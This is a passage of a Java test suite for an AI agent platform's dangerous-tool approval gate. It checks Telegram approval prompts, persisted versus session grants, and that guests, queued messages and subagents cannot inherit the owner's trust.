        TelegramApprovalService.resolve(approvalId, TelegramApprovalCallback.Decision.APPROVE_SESSION, TG_USER);
        assertEquals(Decision.PROCEED, first.get(2, TimeUnit.SECONDS));

        // A session grant must NOT write a durable row.
        assertFalse(Tx.run(() -> ToolApprovalGrant.exists(agent.id, DANGEROUS_TOOL)),
                "APPROVE_SESSION must not persist a ToolApprovalGrant row");

        long promptsAfterFirst = server.countRequests("sendMessage");

        // Simulate a restart: with no persisted grant, the next call must re-prompt.
        DangerousActionGate.clearGrantsForTest();
        var second = runGateAsync(agent, convId, DANGEROUS_TOOL, "{\"command\":\"ls -la\"}");
        var secondId = awaitPromptAndExtractId();
        TelegramApprovalService.resolve(secondId, TelegramApprovalCallback.Decision.APPROVE_ONCE, TG_USER);
        assertEquals(Decision.PROCEED, second.get(2, TimeUnit.SECONDS));
        assertTrue(server.countRequests("sendMessage") > promptsAfterFirst,
                "a session-approved tool must re-prompt once the in-process set is cleared (no persisted grant)");
    }

    @Test
    void preSeededPersistedGrantSuppressesPromptWithNoBotCall() {
        var agent = boundAgent("gate-preseed");
        var convId = telegramConvId(agent);

        // Seed a durable always-grant on a committed tx, as a prior JVM would have left behind.
        Tx.run(() -> { ToolApprovalGrant.upsert(agent, DANGEROUS_TOOL, "telegram", TG_USER); return null; });

        // No in-process grant exists for this fresh process; the gate must read the DB row.
        assertEquals(Decision.PROCEED, guardAsOwnerUnderDeny(agent, convId));
        assertEquals(0, server.countRequests("sendMessage"),
                "a pre-seeded persisted grant must suppress the prompt with no Bot API call");
    }

    // ── Helpers ─────────────────────────────────────────────────────────

    /** Run {@link DangerousActionGate#guard} on a separate thread so the test
     *  thread can resolve the (blocking) approval. */
    private CompletableFuture<Decision> runGateAsync(
            Agent agent, Long convId, String tool, String args) {
        var future = new CompletableFuture<Decision>();
        Thread.ofVirtual().start(() -> future.complete(DangerousActionGate.guard(agent, convId, tool, args)));
        return future;
    }

    /**
     * Dispatch as the binding owner with the off-channel policy at {@code deny}, so a
     * PROCEED can only come from a standing grant — owner-initiated alone resolves as the
     * operator surface, which {@code deny} then aborts.
     */
    private Decision guardAsOwnerUnderDeny(Agent agent, Long convId) {
        return guardAsOwnerUnderDeny(agent, convId, DANGEROUS_TOOL);
    }

    private Decision guardAsOwnerUnderDeny(Agent agent, Long convId, String tool) {
        ConfigService.set(DangerousActionGate.CFG_OFF_CHANNEL_POLICY, "deny");
        try {
            return OwnerTagFixture.inChat(true, convId,
                    () -> DangerousActionGate.guard(agent, convId, tool, "{\"command\":\"ls -la\"}"));
        }
        finally {
            ConfigService.set(DangerousActionGate.CFG_OFF_CHANNEL_POLICY, "allow");
        }
    }

    /** What the gate logged while {@code body} ran on this thread. */
    private static List<String> gateLines(Runnable body) {
        return EventLogger.captureForTest(body).stream()
                .filter(e -> "tool".equals(e.category()) && e.message().startsWith("Dangerous tool"))
                .map(EventLogger.Captured::message)
                .toList();
    }

    /** The text of the prompt whose keyboard carries {@code approvalId}, as the Bot API received it. */
    private String promptTextFor(String approvalId) {
        return server.requests().stream()
                .filter(r -> r.method().equalsIgnoreCase("sendMessage") && r.body().contains(approvalId))
                .findFirst()
                .map(r -> JsonParser.parseString(r.body()).getAsJsonObject().get("text").getAsString())
                .orElseThrow();
    }

    /** Poll the mock server until the approval prompt's sendMessage lands, then
     *  pull the approval id out of its inline-keyboard callback_data. */
    private String awaitPromptAndExtractId() {
        var found = new AtomicReference<String>();
        AwaitFixture.await().untilAsserted(() -> {
            // Take the first recorded prompt whose approval id is STILL pending.
            // Filtering by isPending INSIDE the stream is essential: a test with two
            // sequential prompts has the resolved first prompt in the list, so a plain
            // findFirst() would keep returning that (never-pending) one. It also closes
            // the race where request() sends the prompt just before registering PENDING.
            found.set(server.requests().stream()
                    .filter(r -> r.method().equalsIgnoreCase("sendMessage"))
                    .map(r -> CALLBACK_ID.matcher(r.body()))
                    .filter(Matcher::find)
                    .map(m -> m.group(1))
                    .filter(TelegramApprovalService::isPending)
                    .findFirst()
                    .orElse(null));
            assertNotNull(found.get(), "approval prompt with callback_data never arrived");
        });
        return found.get();
    }

    // --- JCLAW-1353: one operator-turn definition, shared with the standing-grant check ---

    @Test
    void operatorTurnIsTheOwnerOrTheWebOrigin() {
        var agent = unboundAgent("gate-operator-turn");
        var web = webConvId(agent);
        var telegram = telegramConvId(agent);
        var whatsapp = whatsappConvId(agent);
        var voice = Tx.run(() -> ConversationService.create((Agent) Agent.findById(agent.id), "voice", "admin").id);

        assertTrue(DangerousActionGate.operatorTurn(web), "web, unbound");
        assertTrue(DangerousActionGate.operatorTurn(voice), "voice, unbound: it needs the operator's session");
        assertTrue(OwnerTagFixture.inChat(true, telegram, () -> DangerousActionGate.operatorTurn(telegram)),
                "telegram, owner-initiated");
        assertFalse(OwnerTagFixture.inChat(false, telegram, () -> DangerousActionGate.operatorTurn(telegram)),
                "telegram, a guest");
        assertFalse(DangerousActionGate.operatorTurn(whatsapp), "whatsapp, unbound");
    }

    /** An agent with NO Telegram binding (web/Slack/unbound), committed cross-thread. */
    private Agent unboundAgent(String name) {
        return Tx.run(() -> AgentService.create(name, "openrouter", "gpt-4.1"));
    }

    /** A committed Telegram conversation for {@code agent} (channelType="telegram"). */
    private Long telegramConvId(Agent agent) {
        return Tx.run(() -> {
            Agent a = Agent.findById(agent.id);
            return ConversationService.create(a, "telegram", TG_USER).id;
        });
    }

    /** A committed web conversation for {@code agent} — no Telegram approval surface. */
    private Long webConvId(Agent agent) {
        return Tx.run(() -> {
            Agent a = Agent.findById(agent.id);
            return ConversationService.create(a, "web", null).id;
        });
    }

    /** A committed Slack conversation for {@code agent} (channelType="slack"). */
    private Long slackConvId(Agent agent) {
        return Tx.run(() -> {
            Agent a = Agent.findById(agent.id);
            return ConversationService.create(a, "slack", "C0GATETEST").id;
        });
    }

    /** A committed WhatsApp conversation for {@code agent} — an untrusted external peer. */
    private Long whatsappConvId(Agent agent) {
        return Tx.run(() -> {
            Agent a = Agent.findById(agent.id);
            return ConversationService.create(a, "whatsapp", "15551234567").id;
        });
    }

    private Agent boundAgent(String name) {
        // Committed: the gate resolves the binding on its own virtual thread, so it must see the row.
        return Tx.run(() -> {
            var agent = AgentService.create(name, "openrouter", "gpt-4.1");
            var b = new TelegramBinding();
            b.agent = agent;
            b.botToken = BOT_TOKEN;
            b.telegramUserId = TG_USER;
            b.enabled = true;
            b.save();
            return agent;
        });
    }

    private static ToolRegistry.Tool stubTool(String toolName, boolean dangerous) {
        return new ToolRegistry.Tool() {
            @Override public String name() { return toolName; }
            @Override public String description() { return "stub for the gate test"; }
            @Override public Map<String, Object> parameters() {
                return Map.of("type", "object", "properties", Map.of());
            }
            @Override public boolean dangerous() { return dangerous; }
            @Override public String execute(String argsJson, Agent agent) { return "ran " + toolName; }
        };
    }

    // ── JCLAW-1061: the prompt asks "is this really you?"; skip it when the channel
    //    already answered. ──

    @Test
    void ownerInitiatedTurnSkipsThePromptEntirely() {
        // TelegramAccessPolicy serves a DM only to the binding owner, so by the time a turn
        // reaches the gate that question is settled. Asking again is noise, not defense.
        var agent = boundAgent("gate-owner-initiated");
        var convId = telegramConvId(agent);

        var decision = OwnerTagFixture.inChat(true, convId,
                () -> DangerousActionGate.guard(agent, convId, DANGEROUS_TOOL,
                        "{\"command\":\"echo mine\"}"));

        assertEquals(Decision.PROCEED, decision);
        assertEquals(0, server.countRequests("sendMessage"),
                "the operator's own request must not raise a prompt at them");
    }

    @Test
    void aGuestOnTheSameBindingStillPrompts() throws Exception {
        // The other half, and the reason this is not a blanket switch: a mention-gated guest
        // in a Telegram group reaches the same agent and binding, and must still be gated.
        var agent = boundAgent("gate-guest-initiated");
        var convId = telegramConvId(agent);

        var verdict = runGateAsync(agent, convId, DANGEROUS_TOOL, "{\"command\":\"echo theirs\"}");
        var approvalId = awaitPromptAndExtractId();
        TelegramApprovalService.resolve(approvalId, TelegramApprovalCallback.Decision.APPROVE_ONCE, TG_USER);

        assertEquals(Decision.PROCEED, verdict.get(2, TimeUnit.SECONDS));
        assertTrue(server.countRequests("sendMessage") >= 1,
                "a non-owner turn must still raise the prompt");
    }

    @Test
    void unboundMeansNotTheOwner() {
        // Fail-closed polarity: a channel that cannot identify its sender binds nothing, so it
        // keeps prompting.
        var agent = boundAgent("gate-owner-unbound");
        var convId = telegramConvId(agent);

        var verdict = runGateAsync(agent, convId, DANGEROUS_TOOL, "{\"command\":\"echo unknown\"}");
        assertNotNull(awaitPromptAndExtractId(),
                "with nothing bound the turn is not the owner's and must prompt");
        verdict.cancel(true);
    }

    @Test
    void ownerInitiatedStillHonorsAnExplicitDenyPolicy() {
        // Owner-initiated resolves AS the operator surface rather than bypassing the gate, so
        // an operator who set the policy to deny still gets deny — the setting keeps meaning
        // what the Tool Approvals panel says it means.
        var agent = boundAgent("gate-owner-deny");
        var convId = telegramConvId(agent);
        ConfigService.set(DangerousActionGate.CFG_OFF_CHANNEL_POLICY, "deny");
        try {
            var decision = OwnerTagFixture.inChat(true, convId,
                    () -> DangerousActionGate.guard(agent, convId, DANGEROUS_TOOL,
                            "{\"command\":\"echo mine\"}"));
            assertEquals(Decision.ABORT, decision);
        }
        finally {
            ConfigService.set(DangerousActionGate.CFG_OFF_CHANNEL_POLICY, "allow");
        }
    }

    // ── JCLAW-1226: the drain thread must not inherit the finishing turn's trust. ──

    @Test
    void aDrainedGuestMessageIsNotTheOwner() throws Exception {
        // The queue drain forks from the turn that just finished, but re-processes whoever
        // else's message was waiting. Thread.Builder inherits InheritableThreadLocals by
        // default, so OWNER_INITIATED used to cross that fork and wave the guest through.
        var agent = boundAgent("gate-drain-guest");
        var convId = telegramConvId(agent);
        var verdict = new CompletableFuture<Decision>();

        OwnerTagFixture.inChat(true, convId, () ->
                QueueDrainOrchestrator.startDrainThread(() -> verdict.complete(
                        DangerousActionGate.guard(agent, convId, DANGEROUS_TOOL,
                                "{\"command\":\"echo queued\"}"))));

        TelegramApprovalService.resolve(awaitPromptAndExtractId(),
                TelegramApprovalCallback.Decision.DENY, TG_USER);
        assertEquals(Decision.ABORT, verdict.get(2, TimeUnit.SECONDS),
                "a drained message must be gated on its own sender, not the finished turn's");
    }

    @Test
    void aDrainedBatchIsTheOwnersOnlyWhenEveryMessageInItIs() {
        // JF-148: each message records the turn it was enqueued on, and the drain rebinds that.
        var agent = unboundAgent("gate-drain-batch");
        var ownersDm = chat(telegramConvId(agent));
        var group = chat(conversationId(agent, "telegram", "-100"));
        var enqueued = OwnerTagFixture.inChat(true, ownersDm.id, () -> List.of(queuedIn(agent, ownersDm),
                queuedIn(agent, group), new ConversationQueue.QueuedMessage("mine", "telegram", TG_USER, agent)));
        var rulings = withTheOwnersDmTag(() -> List.of(DangerousActionGate.ownerInitiatedIn("telegram", TG_USER),
                DangerousActionGate.ownerInitiatedIn("telegram", "-100")));
        var owners = enqueued.getFirst();
        var guests = enqueued.get(1);

        assertEquals(List.of(true, false, false),
                enqueued.stream().map(ConversationQueue.QueuedMessage::ownerInitiated).toList(),
                "under the owner's DM tag, [the DM's message, a group's message, one naming no chat] each record their "
                        + "own chat's ruling");
        assertEquals(List.of(true, false), rulings, "[the owner's DM, a group] under the owner's DM tag");
        assertTrue(QueueDrainOrchestrator.ownerInitiated(List.of(owners)));
        assertFalse(QueueDrainOrchestrator.ownerInitiated(List.of(guests)));
        assertFalse(QueueDrainOrchestrator.ownerInitiated(List.of(owners, guests)),
                "a collect-mode batch with a guest's message in it is the guest's turn");
        assertFalse(QueueDrainOrchestrator.ownerInitiated(List.of()), "an empty drain is nobody's turn");
    }

    @Test
    void aMessageRestoredAfterARestartDrainsAsAGuests() {
        // JF-148: the stored row records no sender, so the owner's own message replayed at boot fails safe.
        var row = new PendingInbound();
        row.agent = unboundAgent("gate-drain-restored");
        row.channelType = "telegram";
        row.peerId = TG_USER;
        row.text = "sent before the restart";

        var restored = DangerousActionGate.withOwnerInitiated(true, "telegram", TG_USER, () -> ConversationQueue.restore(row));

        assertEquals("sent before the restart", restored.text());
        assertFalse(restored.ownerInitiated());
    }

    // ── JF-148: a call for a tool the turn was not offered never reaches the gate. ──

    @Test
    void aCallForAToolTheTurnWasNotOfferedSendsTheOwnerNoPrompt() throws Exception {
        var agent = boundAgent("gate-not-offered");
        var convId = telegramConvId(agent);

        var refusal = "Error: Tool 'danger_tool' is not enabled for this agent. Do not retry it — "
                + "use only the tools listed in your request.";
        var logged = new AtomicReference<String>();
        var events = EventLogger.captureMatchingForTest(
                e -> agent.name.equals(e.agentId()) && e.message().startsWith("Tool '" + DANGEROUS_TOOL + "' returned"),
                _ -> {
                    try {
                        logged.set(dispatchAsGuest(agent, convId, Set.of(SAFE_TOOL)).get(5, TimeUnit.SECONDS));
                    } catch (Exception e) {
                        throw new AssertionError(e);
                    }
                });

        assertEquals(refusal, logged.get());
        assertEquals(0, server.countRequests("sendMessage"), "the owner must not be asked about a tool the turn never had");
        assertEquals(List.of("Tool '" + DANGEROUS_TOOL + "' returned: " + refusal),
                events.stream().map(Captured::message).toList(),
                "the refusal is logged as any result is");

        // Control: the same guest's call, offered the tool, does ask.
        var offered = dispatchAsGuest(agent, convId, Set.of(SAFE_TOOL, DANGEROUS_TOOL));
        TelegramApprovalService.resolve(awaitPromptAndExtractId(), TelegramApprovalCallback.Decision.DENY, TG_USER);
        assertEquals(DangerousActionGate.abortResult(DANGEROUS_TOOL), offered.get(5, TimeUnit.SECONDS));
    }

    // ── JF-1058: a turn the owner does not read alone is offered no shell, so a stray call asks nobody. ──

    @Test
    void aStrayExecCallOnATurnTheOwnerDoesNotReadAloneIsRefusedAndAsksTheOwnerNothing() throws Exception {
        var agent = boundAgent("gate-exec-not-offered");
        Tx.run(() -> {
            var row = new AgentToolConfig();
            row.agent = Agent.findById(agent.id);
            row.toolName = ToolRegistry.EXEC_TOOL;
            row.enabled = true;
            row.save();
        });
        ToolRegistry.invalidateDisabledToolsCache(agent);
        // The owner's standing grant: their own turns spend it, and it must not carry a stray call through.
        Tx.run(() -> { ToolApprovalGrant.upsert(agent, ToolRegistry.EXEC_TOOL, "telegram", TG_USER); return null; });
        var ownersDm = telegramConvId(agent);
        var group = conversationId(agent, "telegram", "-100300");
        var whatsapp = whatsappConvId(agent);

        var withShell = Set.of(DANGEROUS_TOOL, SAFE_TOOL, ToolRegistry.EXEC_TOOL);
        var withoutShell = Set.of(DANGEROUS_TOOL, SAFE_TOOL);
        assertEquals(withShell, offeredOnTurn(agent, ownersDm, true), "control: the owner's DM is offered the shell");
        assertEquals(List.of(withoutShell, withoutShell, withoutShell), List.of(offeredOnTurn(agent, group, false),
                offeredOnTurn(agent, group, true), offeredOnTurn(agent, whatsapp, false)),
                "a guest in a group, the owner in a group, a WhatsApp sender");

        var refusal = "Error: Tool 'exec' is not enabled for this agent. Do not retry it — "
                + "use only the tools listed in your request.";
        var stray = "{\"command\":\"echo stray\"}";
        assertEquals(List.of(refusal, refusal, refusal), List.of(
                dispatch(agent, group, false, ToolRegistry.EXEC_TOOL, stray, offeredOnTurn(agent, group, false))
                        .get(5, TimeUnit.SECONDS),
                dispatch(agent, group, true, ToolRegistry.EXEC_TOOL, stray, offeredOnTurn(agent, group, true))
                        .get(5, TimeUnit.SECONDS),
                dispatch(agent, whatsapp, false, ToolRegistry.EXEC_TOOL, stray, offeredOnTurn(agent, whatsapp, false))
                        .get(5, TimeUnit.SECONDS)));
        assertEquals(0, server.countRequests("sendMessage"), "the owner must not be asked about a call the turn never had");

        assertEquals(Decision.PROCEED, guardAsOwnerUnderDeny(agent, ownersDm, ToolRegistry.EXEC_TOOL),
                "control: the owner's DM still spends the standing grant, with no prompt");
        assertEquals(0, server.countRequests("sendMessage"));
    }

    // ── JF-1067: a guest's turn of main asks the owner nothing, so a call that needs approval is refused unasked. ──

    private static final String NOT_ON_THIS_TURN = "The 'danger_tool' action is not available on this turn, and nobody "
            + "was asked to approve it. Do not retry it. Say that you cannot do this here, and continue with whatever "
            + "else you can do without it.";
    private static final String SCREENSHOT = "{\"command\":\"take a screenshot\"}";

    @Test
    void aCallThatNeedsApprovalOnAGuestsTurnOfMainIsRefusedUnaskedAndNotRun() throws Exception {
        shortApprovalTimeout();
        var main = boundMain();
        var group = conversationId(main, "telegram", "-100300");

        // Offered on purpose, so the call reaches the gate rather than stopping at the not-offered check.
        var reply = dispatch(main, group, false, DANGEROUS_TOOL, SCREENSHOT, Set.of(SAFE_TOOL, DANGEROUS_TOOL))
                .get(5, TimeUnit.SECONDS);

        assertEquals(NOT_ON_THIS_TURN, reply);
        assertEquals(0, server.countRequests("sendMessage"), "no approval prompt reaches the owner");
    }

    @Test
    void aGuestsTaskFireOfMainIsRefusedUnaskedAndTheOwnersFireStillAsks() {
        shortApprovalTimeout();
        var main = boundMain();
        var guestsRun = taskRun(main, null);
        var ownersRun = taskRun(main, Boolean.TRUE);

        var guests = DangerousActionGate.withFireOrigin("telegram", guestsRun,
                () -> DangerousActionGate.refusal(main, null, DANGEROUS_TOOL, SCREENSHOT, DANGEROUS_TOOL));
        assertEquals(NOT_ON_THIS_TURN, guests);
        assertEquals(0, server.countRequests("sendMessage"), "the guest's fire asks the owner nothing");

        var owners = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.refusal(main, null, DANGEROUS_TOOL, SCREENSHOT, DANGEROUS_TOOL));
        assertEquals(DangerousActionGate.abortResult(DANGEROUS_TOOL), owners,
                "control: the owner's fire asked, and nobody tapped within the timeout");
        assertEquals(1, server.countRequests("sendMessage"), "control: the owner's fire sends one prompt");
    }

    // ── JF-1114: a subagent of main spawned inside a fire takes the fire's ruling, not its chat's ──

    @Test
    void aSubagentOfMainSpawnedByTheOwnersTelegramFireAsksAsTheFireDoes() {
        shortApprovalTimeout();
        var main = boundMain();
        var child = subagentOf(main);
        var ownersRun = taskRun(main, Boolean.TRUE);
        // A fire-started child's chat carries the fire's origin, which classifies as untrusted.
        var childConv = chatStartedBy(ownersRun, child, null);

        var guest = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.guestTurnInMainsWorkspace(child, childConv));
        var reply = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.refusal(child, childConv, DANGEROUS_TOOL, SCREENSHOT, DANGEROUS_TOOL));

        assertFalse(guest, "the child of the owner's fire is no guest's turn of main");
        assertEquals(DangerousActionGate.abortResult(DANGEROUS_TOOL), reply,
                "the child asked, and nobody tapped within the timeout");
        assertEquals(1, server.countRequests("sendMessage"), "the child's call sends one prompt on main's binding");
    }

    @Test
    void aSubagentOfMainSpawnedByAGuestsTelegramFireIsStillRefusedUnasked() {
        shortApprovalTimeout();
        var main = boundMain();
        var child = subagentOf(main);
        var guestsRun = taskRun(main, null);
        var childConv = chatStartedBy(guestsRun, child, null);

        var guest = DangerousActionGate.withFireOrigin("telegram", guestsRun,
                () -> DangerousActionGate.guestTurnInMainsWorkspace(child, childConv));
        var reply = DangerousActionGate.withFireOrigin("telegram", guestsRun,
                () -> DangerousActionGate.refusal(child, childConv, DANGEROUS_TOOL, SCREENSHOT, DANGEROUS_TOOL));

        assertTrue(guest, "the child of a guest's fire is a guest's turn of main");
        assertEquals(NOT_ON_THIS_TURN, reply);
        assertEquals(0, server.countRequests("sendMessage"), "the guest's fire's child asks the owner nothing");
    }

    @Test
    void aGrandchildOfMainUnderTheOwnersTelegramFireIsNoGuest() {
        shortApprovalTimeout();
        var main = boundMain();
        var child = subagentOf(main);
        var grandchild = subagentOf(child);
        var ownersRun = taskRun(main, Boolean.TRUE);
        var childConv = chatStartedBy(ownersRun, child, null);
        var grandchildConv = chatStartedBy(ownersRun, grandchild, childConv);

        var guest = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.guestTurnInMainsWorkspace(grandchild, grandchildConv));
        var reply = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.refusal(grandchild, grandchildConv, DANGEROUS_TOOL, SCREENSHOT, DANGEROUS_TOOL));

        assertFalse(guest, "a grandchild of the owner's fire is no guest's turn of main");
        assertEquals(DangerousActionGate.abortResult(DANGEROUS_TOOL), reply,
                "the grandchild asked, and nobody tapped within the timeout");
        assertEquals(1, server.countRequests("sendMessage"), "the grandchild's call sends one prompt on main's binding");
    }

    // ── JF-1164: a fire's ruling counts only for the chats it started, so a binding leaked onto another turn raises nothing ──

    @Test
    void anOwnersFireLeakedOntoAGuestsChatOfMainLeavesItAGuestsTurn() {
        shortApprovalTimeout();
        var main = boundMain();
        var group = conversationId(main, "telegram", "-100300");
        var ownersRun = taskRun(main, Boolean.TRUE);

        var guest = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.guestTurnInMainsWorkspace(main, group));
        var reply = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.refusal(main, group, DANGEROUS_TOOL, SCREENSHOT, DANGEROUS_TOOL));

        assertTrue(guest, "a guest's group chat of main stays a guest's under the owner's fire");
        assertEquals(NOT_ON_THIS_TURN, reply);
        assertEquals(0, server.countRequests("sendMessage"), "the guest's turn asks the owner nothing");
    }

    // A web fire's origin floors nothing, so the ruling has to read the chat's own channel.
    @Test
    void anOwnersWebFireLeakedOntoAnAppChatOfMainLeavesItAGuestsTurn() {
        shortApprovalTimeout();
        var main = boundMain();
        var appChat = conversationId(main, "app", null);
        var ownersRun = taskRun(main, Boolean.TRUE);

        var guest = DangerousActionGate.withFireOrigin("web", ownersRun,
                () -> DangerousActionGate.guestTurnInMainsWorkspace(main, appChat));
        var reply = DangerousActionGate.withFireOrigin("web", ownersRun,
                () -> DangerousActionGate.refusal(main, appChat, DANGEROUS_TOOL, SCREENSHOT, DANGEROUS_TOOL));

        assertTrue(guest, "a hosted app's chat of main stays a guest's under the owner's web fire");
        assertEquals(NOT_ON_THIS_TURN, reply);
        assertEquals(0, server.countRequests("sendMessage"), "the guest's turn asks the owner nothing");
    }

    // An eval capture binds a fire with no run, and an unstamped chat records none: null must not match null.
    @Test
    void aFireWithNoRunMatchesNoUnstampedChat() {
        var main = boundMain();
        var appChat = conversationId(main, "app", null);

        var guest = DangerousActionGate.withFireOrigin("web",
                () -> DangerousActionGate.guestTurnInMainsWorkspace(main, appChat));

        assertTrue(guest, "a hosted app's chat of main stays a guest's under a run-less web fire");
    }

    @Test
    void aChatAnotherFireStartedIsJudgedByItsOwnRulingUnderTheOwnersFire() {
        shortApprovalTimeout();
        var main = boundMain();
        var child = subagentOf(main);
        var guestsRun = taskRun(main, null);
        var ownersRun = taskRun(main, Boolean.TRUE);
        var guestsChildConv = chatStartedBy(guestsRun, child, null);

        var guest = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.guestTurnInMainsWorkspace(child, guestsChildConv));
        var reply = DangerousActionGate.withFireOrigin("telegram", ownersRun,
                () -> DangerousActionGate.refusal(child, guestsChildConv, DANGEROUS_TOOL, SCREENSHOT, DANGEROUS_TOOL));

        assertTrue(guest, "the guest's fire's child stays a guest's turn of main under the owner's fire");
        assertEquals(NOT_ON_THIS_TURN, reply);
        assertEquals(0, server.countRequests("sendMessage"), "the guest's fire's child asks the owner nothing");
    }

    // ── JF-1166: the owner's tag counts only in its chat's tree, so one leaked onto another raises nothing ──

    @Test
    void anOwnersTagLeakedOntoAnAppChatOfMainLeavesItAGuestsTurn() throws Exception {
        shortApprovalTimeout();
        ToolRegistry.publish(List.of(stubTool(DANGEROUS_TOOL, true), stubTool(SAFE_TOOL, false),
                stubTool(FILESYSTEM_TOOL, false), new JClawApiTool(), new ShellExecTool()));
        var main = boundMain();
        var ownersDm = telegramConvId(main);
        var appChat = conversationId(main, "app", null);
        var watched = Set.of(DANGEROUS_TOOL, SAFE_TOOL, FILESYSTEM_TOOL, JCLAW_API, ToolRegistry.EXEC_TOOL);

        var guest = OwnerTagFixture.inChat(true, ownersDm,
                () -> DangerousActionGate.guestTurnInMainsWorkspace(main, appChat));
        var offered = OwnerTagFixture.inChat(true, ownersDm, () -> offeredOnTurnAsBound(main, appChat));
        var reply = OwnerTagFixture.inChat(true, ownersDm, () -> dispatchAsBound(main, appChat, DANGEROUS_TOOL,
                SCREENSHOT, Set.of(SAFE_TOOL, DANGEROUS_TOOL))).get(5, TimeUnit.SECONDS);
        var ownersOwn = OwnerTagFixture.inChat(true, ownersDm, () -> offeredOnTurnAsBound(main, ownersDm));

        assertTrue(guest, "the owner's tag for their DM leaves a hosted app's chat of main a guest's turn");
        assertEquals(Set.of(SAFE_TOOL), intersection(offered, watched),
                "the app chat's turn is offered no tool that asks, no owner-only tool and no file tool");
        assertEquals(NOT_ON_THIS_TURN, reply);
        assertEquals(0, server.countRequests("sendMessage"), "the app chat's turn asks the owner nothing");
        assertEquals(watched, intersection(ownersOwn, watched), "control: the owner's DM, its own chat, is offered all five");
    }

    @Test
    void anOwnersTagLeakedOntoAGuestsDmOfACustomAgentOffersNoOwnerTool() {
        ToolRegistry.publish(List.of(stubTool(SAFE_TOOL, false), new JClawApiTool(), new ShellExecTool()));
        var agent = boundAgent("gate-custom-dm-leak");
        Tx.run(() -> {
            for (var tool : List.of(JCLAW_API, ToolRegistry.EXEC_TOOL)) {
                var row = new AgentToolConfig();
                row.agent = Agent.findById(agent.id);
                row.toolName = tool;
                row.enabled = true;
                row.save();
            }
        });
        ToolRegistry.invalidateDisabledToolsCache(agent);
        var guestsDm = conversationId(agent, "telegram", "777");
        var ownersDm = telegramConvId(agent);
        var ownerOnly = Set.of(JCLAW_API, ToolRegistry.EXEC_TOOL);

        var readsAlone = OwnerTagFixture.inChat(true, ownersDm, () -> List.of(
                DangerousActionGate.ownerReadsAlone(guestsDm), DangerousActionGate.ownerReadsAlone(ownersDm)));
        var offered = OwnerTagFixture.inChat(true, ownersDm, () -> offeredOnTurnAsBound(agent, guestsDm));
        var ownersOwn = OwnerTagFixture.inChat(true, ownersDm, () -> offeredOnTurnAsBound(agent, ownersDm));

        assertEquals(List.of(false, true), readsAlone, "[a guest's DM, the owner's DM] under the owner's DM tag");
        assertEquals(Set.of(), intersection(offered, ownerOnly), "the guest's DM is offered no owner-only tool");
        assertEquals(ownerOnly, intersection(ownersOwn, ownerOnly), "control: the owner's DM is offered both");
    }

    @Test
    void anOwnersTagWithNoPeerCountsForNoChat() {
        var agent = unboundAgent("gate-no-peer-tag");
        var fireChild = conversationId(agent, "telegram", null);

        var rulings = DangerousActionGate.withOwnerInitiated(true, chat(fireChild), () -> List.of(
                DangerousActionGate.ownerInitiatedIn("telegram", null), DangerousActionGate.ownerInitiatedIn(fireChild),
                DangerousActionGate.operatorTurn(fireChild)));

        assertEquals(List.of(false, false, false), rulings,
                "[keyed, by conversation, operator turn] for a chat keyed (telegram, no peer), as a fire's child is");
    }

    @Test
    void anOwnersTagCountsForNoTurnWithoutAChat() {
        var main = boundMain();
        var guestsRun = taskRun(main, null);

        // As a run-now from the owner's DM starts a guest's task: the fire runs under the DM's tag.
        var rulings = withTheOwnersDmTag(() -> DangerousActionGate.withFireOrigin("telegram", guestsRun,
                () -> List.of(DangerousActionGate.operatorTurn(null), AgentRunner.fireOffersOwnerTools(guestsRun),
                        DangerousActionGate.guestTurnOfMain(main, null))));

        assertEquals(List.of(false, false, true), rulings,
                "[operator turn, fire offers owner tools, guest's turn of main] with no chat in hand: a fire's ruling "
                        + "comes from its task, never from an inherited tag");
    }

    // ── JF-1169: two agents' chats in one group share a channel and peer, so the tag counts only in its own tree ──

    private static final String GROUP = "-100900";

    @Test
    void anOwnersTagCountsInItsChatTreeAndNotInAnotherAgentsChatInTheGroup() {
        var agent = unboundAgent("gate-tree-a");
        var helper = subagentOf(agent);
        var own = conversationId(agent, "telegram", GROUP);
        var child = chatUnder(helper, own);
        var grandchild = chatUnder(helper, child);
        var calleesChat = chatUnder(unboundAgent("gate-tree-callee"), own);
        var othersChat = conversationId(unboundAgent("gate-tree-b"), "telegram", GROUP);
        var ids = List.of(own, child, grandchild, calleesChat, othersChat);
        var held = ids.stream().map(DangerousActionGateTest::chat).toList();

        var holding = OwnerTagFixture.inChat(true, own, () -> EntityFetches.of(Conversation.class,
                () -> held.stream().map(DangerousActionGate::ownerInitiatedIn).toList()));
        record ById(List<Boolean> first, EntityFetches<List<Boolean>> again) {}
        var byId = OwnerTagFixture.inChat(true, own, () -> new ById(
                ids.stream().map(DangerousActionGate::ownerInitiatedIn).toList(),
                EntityFetches.of(Conversation.class,
                        () -> ids.stream().map(DangerousActionGate::ownerInitiatedIn).toList())));
        var oneFind = EntityFetches.of(Conversation.class, () -> chat(grandchild) != null);
        var oneCheck = OwnerTagFixture.inChat(true, own,
                () -> EntityFetches.of(Conversation.class, () -> DangerousActionGate.ownerInitiatedIn(grandchild)));

        var expected = List.of(true, true, true, true, false);
        assertEquals(expected, holding.result(), "[own, child, grandchild, callee's, another agent's in the group] held");
        assertEquals(List.of(0L, 0L), List.of(holding.fetches(), holding.loads()),
                "[fetches, loads] of Conversation for the five held: the walk up a held chat's parents reads nothing");
        assertEquals(expected, byId.first(), "the same five by id");
        assertEquals(expected, byId.again().result(), "the same five by id, again");
        assertEquals(0L, byId.again().loads(), "a chat found in the tree, or outside it, is not read again");
        assertEquals(3L, oneFind.loads(), "control: one find of the grandchild loads it with its two parents");
        assertEquals(List.of(oneFind.fetches(), oneFind.loads()), List.of(oneCheck.fetches(), oneCheck.loads()),
                "an id-only check of a chat not yet found reads what one find of it reads, and nothing more");
    }

    @Test
    void anOwnersTagLeakedOntoAnotherAgentsGroupChatPromptsTheOwner() throws Exception {
        var ownersChat = conversationId(unboundAgent("gate-group-a"), "telegram", GROUP);
        var other = boundAgent("gate-group-b");
        var othersChat = conversationId(other, "telegram", GROUP);
